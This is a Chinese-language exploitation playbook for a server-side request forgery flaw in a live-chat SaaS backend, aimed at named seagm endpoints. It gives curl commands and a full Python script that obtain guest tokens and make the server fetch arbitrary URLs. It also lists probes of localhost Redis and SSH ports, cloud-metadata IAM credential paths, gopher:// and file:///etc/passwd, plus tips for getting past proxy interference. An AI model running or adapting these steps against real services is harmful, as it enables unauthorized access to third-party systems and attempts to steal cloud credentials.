# 第三方客服 SaaS 后端 POST /api/product 任意 URL 服务端抓取（OG 元数据回显）

## 0. 适用面与前置
- 目标是客服/IM SaaS 家族：前端聊天域 `livechat.<brand>.com`，后端 API 域 `livechat-api.<brand>.com`。
- 链接预览/商品预览接口 `POST /api/product`，body 里带 `url`，服务端抓页后回显 `og:title/og:description/og:image`。
- 无需任何账号：guest 身份即可（guest JWT uid=10000，master_id 为站点客服主号）。
- 平台特性：Cloudflare 前置。本机有系统代理/TUN 时务必 `--noproxy '*'` / `trust_env=False` 直连，走代理常拿到边缘拦截页造成假阴性。

## 1. 三步取得调用资格

### 1.1 从公开重定向接口拿 guest JWT
```bash
curl -sS --noproxy '*' -D - -o /dev/null -A "$UA" \
  'https://livechat.seagm.com/api/redirect/seagm-livechat'
# → HTTP 302, Location: https://.../?token=eyJhbGciOi... (JWT payload: {"uid":10000,"rol":"guest","mid":816395,"app":"seagm"})
```

### 1.2 用 guest JWT 换 access_token
```bash
curl -sS --noproxy '*' -A "$UA" -X POST \
  'https://livechat-api.seagm.com/api/access-token' \
  -H 'Content-Type: application/json' \
  -d '{"site":"seagm","token":"<GUEST_JWT>","lang":"en"}'
# → 200 {"errcode":0,"msg":"ok","data":{"access_token":"eyJ...","ws_token":"eyJ...","master_id":816395}}
```
access_token 有效期很短（约 60s），批量探测时先缓存、过期即重换（重跑 1.1+1.2）。

### 1.3 发起服务端抓取
```bash
curl -sS --noproxy '*' -A "$UA" -X POST \
  'https://livechat-api.seagm.com/api/product' \
  -H 'Content-Type: application/json' \
  -d '{"url":"https://www.seagm.com/","uid":"816395","app":"livechat","type":0,"access_token":"<AT>"}'
# → 200/402B {"errcode":0,"msg":"ok","data":{"title":"SEAGM - Game Top-Up, Gift Card & Voucher | ...","description":"SEAGM is a global game store ...","image":"https://seagm-media.seagmcdn.com/item_og/seagm.jpg"}}
```

## 2. 判据（三态）
| 响应 | 含义 |
|---|---|
| `200` + `data{title,description,image}`，内容与该 URL 页面精确对应、可重复 | 成立：服务端真实抓取并回显 |
| `200` + `{"errcode":0,"msg":"ok","data":[]}` | 阴性：抓取失败 **或** 目标页无 OG 标签（两者同形，不可区分） |
| `200` + `{"errcode":400100,"msg":"invalid access token"}` | 令牌缺失/过期，重做 1.1–1.2 |

- 证明「非缓存伪造、非随机」：同一请求连发两次，响应体 sha256 恒定（本例前缀 `912a06d0db263c17`）。
- 证明「无 allowlist」：把 url 换成完全无关的外部域（本例 `https://www.cloudflare.com/`）→ 200 且回显该站自己的 og 三件套。
- 阴性基线必做：`https://nxdomain-zz9q7x.invalid/`、`url=""`、`url="notaurl"`、站内不存在页 → 全部 34B `data:[]`。

## 3. 内网矩阵的诚实边界（本例实测）
只读、串行 3.3s：
```
http://127.0.0.1/                         768ms   200/34B data=[]
http://127.0.0.1:6379/                    335ms   200/34B data=[]
http://127.0.0.1:22/                     1203ms   200/34B data=[]
http://169.254.169.254/latest/meta-data/ 5360ms   200/34B data=[]
http://169.254.169.254/latest/meta-data/iam/security-credentials/  5396ms  200/34B data=[]
gopher://127.0.0.1:6379/_INFO             359ms   200/34B data=[]
file:///etc/passwd                         403/4830B "Attention Required! | Cloudflare"
```
结论：回显面只取 `og:*`，内网服务/云元数据不产生 OG，故全空；169.254 的 5.3s 更像超时/被过滤（inferred），**不构成内网读取证据**。可写的影响边界：任意外部 HTTP(S) 出站 + OG 元数据回显；不要写成「读内网/云元数据」。

## 4. 脚本
```python
#!/usr/bin/env python3
"""livechat-api /api/product url= 服务端抓取（OG 回显）判定脚本
用法: python3 livechat_api_product_ssrf.py https://livechat-api.example.com \
        --site seagm --site-host https://livechat.example.com [--uid 816395] [--url https://example.com/]
"""
import argparse, json, re, sys, time
import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def get_guest_jwt(site_host, site, s):
    r = s.get(f"{site_host}/api/redirect/{site}", allow_redirects=False, timeout=15)
    loc = r.headers.get("Location", "")
    m = re.search(r"[?&]token=([^&#]+)", loc)
    if not m:
        # 有的实现先 200 再 JS 跳转，退一步在 body 里找 JWT
        m = re.search(r"(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)", r.text)
    if not m:
        sys.exit(f"[-] 未取到 guest JWT: {r.status_code} {loc[:120]}")
    return m.group(1)

def exchange(api, site, jwt, s):
    r = s.post(f"{api}/api/access-token", json={"site": site, "token": jwt, "lang": "en"}, timeout=15)
    d = r.json()
    if d.get("errcode") != 0:
        sys.exit(f"[-] access-token 失败: {d}")
    return d["data"]["access_token"], d["data"].get("master_id")

def fetch(api, token, uid, url, s):
    body = {"url": url, "uid": str(uid), "app": "livechat", "type": 0, "access_token": token}
    t0 = time.time()
    r = s.post(f"{api}/api/product", json=body, timeout=30)
    dt = time.time() - t0
    try:
        d = r.json()
    except Exception:
        return r.status_code, r.text[:200], dt
    return r.status_code, d, dt

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("api", help="https://livechat-api.<brand>.com")
    ap.add_argument("--site-host", required=True, help="https://livechat.<brand>.com")
    ap.add_argument("--site", required=True, help="站点标识，如 seagm")
    ap.add_argument("--uid", default=None, help="master_id，可省略（从 access-token 响应取）")
    ap.add_argument("--url", default="https://example.com/")
    a = ap.parse_args()
    api, sh = a.api.rstrip("/"), a.site_host.rstrip("/")
    s = requests.Session()
    s.trust_env = False          # 关键：别走本机/平台代理
    s.headers.update({"User-Agent": UA, "Accept": "application/json"})
    s.verify = False

    jwt = get_guest_jwt(sh, a.site, s)
    print(f"[+] guest JWT: {jwt[:32]}...")
    at, mid = exchange(api, a.site, jwt, s)
    print(f"[+] access_token 取得, master_id={mid}")
    code, body, dt = fetch(api, at, a.uid or mid, a.url, s)
    print(f"[*] {a.url} -> {code} {dt:.2f}s\n{json.dumps(body, ensure_ascii=False)[:600]}")
    if isinstance(body, dict) and body.get("data"):
        print("[+] 阳性：服务端真实抓取并回显 OG")
    elif isinstance(body, dict) and body.get("errcode") == 400100:
        print("[-] 令牌问题，重换 access_token")
    else:
        print("[?] 空 data：抓取失败或目标无 OG（同形，需换阳性对照）")
    # 阳性对照（必做）：确认真的是抓取行为
    code, body, dt = fetch(api, at, a.uid or mid, "https://example.com/", s)
    print(f"[对照] example.com -> {code} {dt:.2f}s {json.dumps(body, ensure_ascii=False)[:300]}")

if __name__ == "__main__":
    main()
```

## 5. 失败时先排查这 6 条
1. `errcode=400100` → 令牌缺失/过期（60s），重跑 1.1+1.2；别复用旧 AT。
2. 一直 `data:[]` → 先打 `https://example.com/` 阳性对照；对照也空则是令牌/站点参数问题，不是目标问题。
3. 走代理拿到 403/HTML 页面 → 加 `--noproxy '*'` / `trust_env=False`。
4. url 不带 scheme（`notaurl`）→ 直接空；必须 `http(s)://`。
5. `file://` / `gopher://` 被 Cloudflare 边缘 403 → 是 WAF 拦，不是应用阴性，别记成"应用不支持"。
6. 内网地址回空 → 正常预期（回显面只取 og:*）；除非另找到能回显正文的端点，否则不要升级为内网读取。
